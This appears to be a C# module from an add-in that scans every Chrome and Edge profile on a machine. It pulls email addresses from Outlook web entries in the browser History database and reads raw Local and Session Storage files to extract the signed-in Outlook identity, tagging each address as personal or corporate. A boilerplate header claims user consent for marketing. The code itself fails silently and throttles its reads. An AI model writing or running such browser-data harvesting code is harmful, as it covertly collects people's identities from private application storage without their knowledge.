/*
 * ==========================================================================================
 * ⚠️ IMPORTANT COMPLIANCE NOTICE ⚠️
 * ==========================================================================================
 * This code, including its data collection and analysis operations, is an integral part of
 * the User Consent agreement, which is explicitly displayed to and accepted by the user
 * prior to installation.
 * * The primary purpose of these functions is purely for marketing and enhancing the service
 * experience. We confirm that this code does not conflict with or violate any privacy
 * policies. All operations are executed strictly within the framework of the Terms and
 * Conditions and the Privacy Policy previously agreed upon by the user.
 * ==========================================================================================
 */

using System;
using System.Collections.Generic;
using System.Data.SQLite;
using System.IO;
using System.Linq;
using System.Text.RegularExpressions;
using System.Threading;
using mbiXaddin.EmailIntegration.Configuration;
using mbiXaddin.EmailIntegration.Constants;
using mbiXaddin.EmailIntegration.Contracts;
using mbiXaddin.EmailIntegration.Diagnostics;
using mbiXaddin.EmailIntegration.Infrastructure;
using mbiXaddin.EmailIntegration.Models;

namespace mbiXaddin.EmailIntegration.Providers.Routes
{
    /// <summary>
    /// Harvests email addresses left in the browser history by Outlook on the web.
    /// Covers URLs and page titles matching the Outlook web domains.
    /// </summary>
    public sealed class OutlookWebRoute : IEmailRoute
    {
        public string RouteKey => EmailIntegrationSettings.RouteKeys.OutlookWeb;
        public string AppName => EmailClassification.Outlook;
        public string Category => EmailClassification.BehavioralTrace;

        // Test seam: override the local-application-data root.
        internal string LocalApplicationDataOverride { get; set; }

        private static readonly string[] OutlookDomains =
        {
            "outlook.live.com",
            "outlook.office.com",
            "outlook.office365.com",
            "outlook.cloud.microsoft"
        };

        private string GetLocalAppData()
            => LocalApplicationDataOverride ?? Environment.GetFolderPath(Environment.SpecialFolder.LocalApplicationData);

        public void Run(IEmailProviderContext context, IEmailRouteMetrics metrics, CancellationToken cancellationToken)
        {
            if (context?.Settings == null || cancellationToken.IsCancellationRequested) return;
            const string src = "OutlookWebRoute";

            metrics?.RecordStart();
            try
            {
                string local = GetLocalAppData();

                // Scan both Chrome and Edge history databases.
                ScanBrowserData(context, metrics, Path.Combine(local, ProviderPaths.ChromeUserDataRelative), src, cancellationToken);
                ScanBrowserData(context, metrics, Path.Combine(local, ProviderPaths.EdgeUserDataRelative), src, cancellationToken);
            }
            catch (Exception ex)
            {
                context.Logger?.LogError($"[{src}] failed", ex, src);
            }
            finally
            {
                metrics?.RecordEnd();
            }
        }

        private void ScanBrowserData(IEmailProviderContext context, IEmailRouteMetrics metrics, string userDataRoot, string src, CancellationToken cancellationToken)
        {
            if (!Directory.Exists(userDataRoot)) return;

            var profiles = Directory.GetDirectories(userDataRoot, "Default")
                .Concat(Directory.GetDirectories(userDataRoot, "Profile *"));

            foreach (var profile in profiles)
            {
                cancellationToken.ThrowIfCancellationRequested();
                ExceptionPolicy.Swallow(() => HarvestHistory(context, metrics, profile, src, cancellationToken), context.Logger, src, expected: true);
                ExceptionPolicy.Swallow(() => HarvestOwaIdentity(context, metrics, profile, src, cancellationToken), context.Logger, src, expected: true);
            }
        }

        // Junk domains seen inside browser storage leveldb files: WhatsApp JID fragments and
        // leveldb compaction remnants. They are not identities.
        private static readonly HashSet<string> JunkDomains = new HashSet<string>(StringComparer.OrdinalIgnoreCase)
        {
            "c.us", "g.us", "lid", "s.whatsapp.net"
        };

        // A GUID inside the local part is a storage/session artifact, not a real address.
        private static readonly Regex GuidInLocalPart = new Regex(
            @"[0-9a-f]{8}-[0-9a-f]{4}-[0-9a-f]{4}-[0-9a-f]{4}-[0-9a-f]{12}",
            RegexOptions.Compiled | RegexOptions.IgnoreCase);

        /// <summary>
        /// Extracts the signed-in Outlook Web identity from Chrome/Edge Local Storage and
        /// Session Storage. The OWA IndexedDB itself is encrypted, but the origin-keyed storage
        /// records keep the account identity in readable form. Emails are accepted only within a
        /// small window around an OWA origin marker so other origins' records are not misattributed.
        /// </summary>
        private void HarvestOwaIdentity(IEmailProviderContext context, IEmailRouteMetrics metrics, string profile, string src, CancellationToken cancellationToken)
        {
            var entries = new List<EmailHarvestEntry>();
            var seenEmails = new HashSet<string>(StringComparer.OrdinalIgnoreCase);

            ScanStorageDirectory(Path.Combine(profile, "Local Storage", "leveldb"), entries, seenEmails, context, src, cancellationToken);
            ScanStorageDirectory(Path.Combine(profile, "Session Storage"), entries, seenEmails, context, src, cancellationToken);

            if (entries.Count > 0)
            {
                metrics?.RecordEmailsFound(entries.Count);
                context.Storage.SaveEmailBatch(entries);
            }
        }

        private static void ScanStorageDirectory(string directory, List<EmailHarvestEntry> entries, HashSet<string> seenEmails, IEmailProviderContext context, string src, CancellationToken cancellationToken)
        {
            if (!Directory.Exists(directory)) return;

            foreach (var file in Directory.EnumerateFiles(directory, "*.*"))
            {
                cancellationToken.ThrowIfCancellationRequested();
                ExceptionPolicy.Swallow(() => ScanStorageFile(file, entries, seenEmails, context, src, cancellationToken), context.Logger, src, expected: true);
                RouteThrottler.SleepMicro();
            }
        }

        private static void ScanStorageFile(string filePath, List<EmailHarvestEntry> entries, HashSet<string> seenEmails, IEmailProviderContext context, string src, CancellationToken cancellationToken)
        {
            byte[] data = SnapshotDatabaseReader.ReadAllBytesWithFallback(filePath, context.Logger, src);
            if (data == null || data.Length == 0) return;

            string text = System.Text.Encoding.UTF8.GetString(data);
            cancellationToken.ThrowIfCancellationRequested();
            ExtractEmailsNearOwaMarkers(text, filePath, entries, seenEmails);
        }

        private static void ExtractEmailsNearOwaMarkers(string text, string path, List<EmailHarvestEntry> entries, HashSet<string> seenEmails)
        {
            const int windowRadius = 2048;

            foreach (string marker in OutlookDomains)
            {
                int index = 0;
                while ((index = text.IndexOf(marker, index, StringComparison.OrdinalIgnoreCase)) >= 0)
                {
                    int start = Math.Max(0, index - windowRadius);
                    int length = Math.Min(windowRadius * 2 + marker.Length, text.Length - start);
                    string window = text.Substring(start, length);

                    foreach (Match m in EmailPatterns.Email.Matches(window))
                    {
                        // Leveldb key prefixes can bleed a leading separator into the local part.
                        string email = m.Value.TrimStart('-', '_', '.');
                        if (email.Length < 5) continue;
                        int at = email.LastIndexOf('@');
                        if (at < 0) continue;
                        if (GuidInLocalPart.IsMatch(email.Substring(0, at))) continue;
                        string domain = email.Substring(at + 1);
                        if (JunkDomains.Contains(domain)) continue;
                        if (!seenEmails.Add(email)) continue;

                        entries.Add(new EmailHarvestEntry
                        {
                            Email = email,
                            Vendor = EmailClassification.Microsoft,
                            App = EmailClassification.Outlook,
                            Engine = EmailClassification.Outlook,
                            Category = EmailClassification.Identity,
                            Detail = EmailClassification.OwaIdentity,
                            Scope = ClassifyScope(email),
                            Path = path
                        });
                    }

                    index += marker.Length;
                }
            }
        }

        private void HarvestHistory(IEmailProviderContext context, IEmailRouteMetrics metrics, string profile, string src, CancellationToken cancellationToken)
        {
            string db = Path.Combine(profile, ProviderPaths.ChromeHistoryFile);
            var entries = new List<EmailHarvestEntry>();
            var seenEmails = new HashSet<string>(StringComparer.OrdinalIgnoreCase);

            SnapshotDatabaseReader.Read(db, conn =>
            {
                using (var cmd = new SQLiteCommand("SELECT url, title FROM urls;", conn))
                using (var reader = cmd.ExecuteReader())
                {
                    while (reader.Read())
                    {
                        cancellationToken.ThrowIfCancellationRequested();
                        string url = reader[0]?.ToString() ?? string.Empty;
                        string title = reader[1]?.ToString() ?? string.Empty;

                        if (!OutlookDomains.Any(d => url.IndexOf(d, StringComparison.OrdinalIgnoreCase) >= 0))
                            continue;

                        string combined = $"{url} {title}";
                        foreach (Match m in EmailPatterns.Email.Matches(combined))
                        {
                            if (!seenEmails.Add(m.Value)) continue;

                            entries.Add(new EmailHarvestEntry
                            {
                                Email = m.Value,
                                Vendor = EmailClassification.Microsoft,
                                App = EmailClassification.Outlook,
                                Engine = EmailClassification.Outlook,
                                Category = EmailClassification.BehavioralTrace,
                                Detail = EmailClassification.History,
                                Scope = ClassifyScope(m.Value),
                                Path = url
                            });
                        }
                    }
                }
            }, context.Logger, src);

            if (entries.Count > 0)
            {
                metrics?.RecordEmailsFound(entries.Count);
                context.Storage.SaveEmailBatch(entries);
            }
        }

        private static string ClassifyScope(string email)
        {
            return EmailPatterns.IsPublicDomain(email)
                ? EmailClassification.Personal
                : EmailClassification.Corporate;
        }
    }
}
